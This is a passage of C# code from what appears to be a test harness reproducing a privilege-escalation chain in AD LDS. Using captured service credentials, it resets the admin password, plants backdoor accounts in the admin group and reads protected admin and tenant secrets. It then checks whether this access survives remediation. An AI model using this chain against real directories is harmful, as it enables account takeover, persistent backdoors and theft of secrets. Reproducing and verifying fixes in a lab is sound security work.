            if (i == 1)
            {
                reset = ResetAdminPassword(cap.User, cap.Password, _cfg.AdldsAdminDn, adminNewPw);
                Add("ADLDS_ADMIN_PW_RESET", reset);
                Write($"ROUND {rt} ADLDS_RESET secure=True ok={reset}");
            }
            var admin = SearchWithCreds(_cfg.AdldsAdminDn, adminNewPw, _cfg.AdldsAdminSecretDn);
            Add("ADLDS_ADMIN_BIND", admin.BindOk);
            Add("ADLDS_ADMIN_READ_ADMIN_SECRET", admin.BindOk && !string.IsNullOrEmpty(admin.Secret));
            Write($"ROUND {rt} ADLDS_ADMIN reset={reset} bind={admin.BindOk} adminSecretRead={!string.IsNullOrEmpty(admin.Secret)} adminSecretSha256={Hash(admin.Secret)}");

            string bdDn = $"CN=eop439adldsbd-{tag}-{i},{_cfg.AdldsUsersOu}";
            string bdPw = "SynthAdldsBd-" + Guid.NewGuid().ToString("N") + "!aA1";
            bool added = CreateBackdoorAndAdd(_cfg.AdldsAdminDn, adminNewPw, bdDn, "eop439adldsbd-" + tag + "-" + i, bdPw, _cfg.AdldsAdminGroupDn);
            Add("ADLDS_ADD_BACKDOOR", added);
            var bdAdmin = SearchWithCreds(bdDn, bdPw, _cfg.AdldsAdminSecretDn);
            Add("ADLDS_BACKDOOR_BIND", bdAdmin.BindOk);
            Add("ADLDS_BACKDOOR_READ_ADMIN_SECRET", bdAdmin.BindOk && !string.IsNullOrEmpty(bdAdmin.Secret));
            var bdTenant = SearchWithCreds(bdDn, bdPw, _cfg.AdldsTenantSecretDn);
            Add("ADLDS_BACKDOOR_READ_TENANT_SECRET", bdTenant.BindOk && !string.IsNullOrEmpty(bdTenant.Secret));
            Write($"ROUND {rt} ADLDS_ESCALATE add={added} bdBind={bdAdmin.BindOk} adminSecretRead={!string.IsNullOrEmpty(bdAdmin.Secret)} adminSecretSha256={Hash(bdAdmin.Secret)} tenantRead={!string.IsNullOrEmpty(bdTenant.Secret)} tenantSha256={Hash(bdTenant.Secret)}");
            if (added && bdAdmin.BindOk) { state.BackdoorDns.Add(bdDn); state.BackdoorPasswords.Add(bdPw); }
            state.AdminDn = _cfg.AdldsAdminDn; state.AdminNewPassword = adminNewPw;
        }
        if (!string.IsNullOrEmpty(_cfg.StateFile))
            File.WriteAllText(_cfg.StateFile, JsonSerializer.Serialize(state, new JsonSerializerOptions { WriteIndented = true }));
        WriteSummary(rounds);
        return 0;
    }

    public int RunVerify(int rounds, bool expectSvcFail)
    {
        LogIdentity();
        if (!File.Exists(_cfg.StateFile)) { Write("VERIFY_STATE_MISSING"); WriteSummary(0); return 2; }
        var state = JsonSerializer.Deserialize<ClientState>(File.ReadAllText(_cfg.StateFile)) ?? new ClientState();
        Write($"VERIFY_STATE captured={state.CapturedUsers.Count} backdoors={state.BackdoorDns.Count} adminDn={state.AdminDn}");
        for (int i = 1; i <= rounds; i++)
        {
            bool svcBindOk = false, svcRead = false, adminOk = false, bdAdminOk = false, bdTenantOk = false;
            string adminHash = "", bdAdminHash = "", bdTenantHash = "";
            if (state.CapturedUsers.Count > 0 && state.CapturedPasswords.Count > 0)
            {
                var svc = SearchWithCreds(state.CapturedUsers[0], state.CapturedPasswords[0], _cfg.AdldsTenantSecretDn);
                svcBindOk = svc.BindOk; svcRead = svc.BindOk && !string.IsNullOrEmpty(svc.Secret);
            }
            if (!string.IsNullOrEmpty(state.AdminDn) && !string.IsNullOrEmpty(state.AdminNewPassword))
            {
                var admin = SearchWithCreds(state.AdminDn, state.AdminNewPassword, _cfg.AdldsAdminSecretDn);
                adminOk = admin.BindOk && !string.IsNullOrEmpty(admin.Secret);
                adminHash = Hash(admin.Secret);
            }
            int idx = i - 1;
            if (idx < state.BackdoorDns.Count && idx < state.BackdoorPasswords.Count)
            {
                var bdAdmin = SearchWithCreds(state.BackdoorDns[idx], state.BackdoorPasswords[idx], _cfg.AdldsAdminSecretDn);
                bdAdminOk = bdAdmin.BindOk && !string.IsNullOrEmpty(bdAdmin.Secret);
                bdAdminHash = Hash(bdAdmin.Secret);
                var bdTenant = SearchWithCreds(state.BackdoorDns[idx], state.BackdoorPasswords[idx], _cfg.AdldsTenantSecretDn);
                bdTenantOk = bdTenant.BindOk && !string.IsNullOrEmpty(bdTenant.Secret);
                bdTenantHash = Hash(bdTenant.Secret);
            }
            if (expectSvcFail)
            {
                Add("ADLDS_REMEDIATED_SVC_CRED_REJECTED", !svcBindOk);
                Add("ADLDS_REMEDIATED_ADMIN_READ_ADMIN_SECRET", adminOk);
                Add("ADLDS_REMEDIATED_BACKDOOR_READ_ADMIN_SECRET", bdAdminOk);
                Add("ADLDS_REMEDIATED_BACKDOOR_READ_TENANT_SECRET", bdTenantOk);
                Write($"ROUND adldsremediation{i} svcCredBindOk={svcBindOk} svcCredRejected={!svcBindOk} adminRead={adminOk} backdoorAdminRead={bdAdminOk} backdoorTenantRead={bdTenantOk} adminSecretSha256={adminHash} bdAdminSha256={bdAdminHash} bdTenantSha256={bdTenantHash}");
            }
            else
            {
                Add("ADLDS_REUSE_SVC_CRED_READ", svcRead);
                Add("ADLDS_REUSE_ADMIN_READ_ADMIN_SECRET", adminOk);
                Add("ADLDS_REUSE_BACKDOOR_READ_ADMIN_SECRET", bdAdminOk);
                Add("ADLDS_REUSE_BACKDOOR_READ_TENANT_SECRET", bdTenantOk);
                Write($"ROUND adldsverify{i} svcCredRead={svcRead} adminRead={adminOk} backdoorAdminRead={bdAdminOk} backdoorTenantRead={bdTenantOk} adminSecretSha256={adminHash} bdAdminSha256={bdAdminHash} bdTenantSha256={bdTenantHash}");
            }
        }
        WriteSummary(rounds);
        return 0;
    }
}
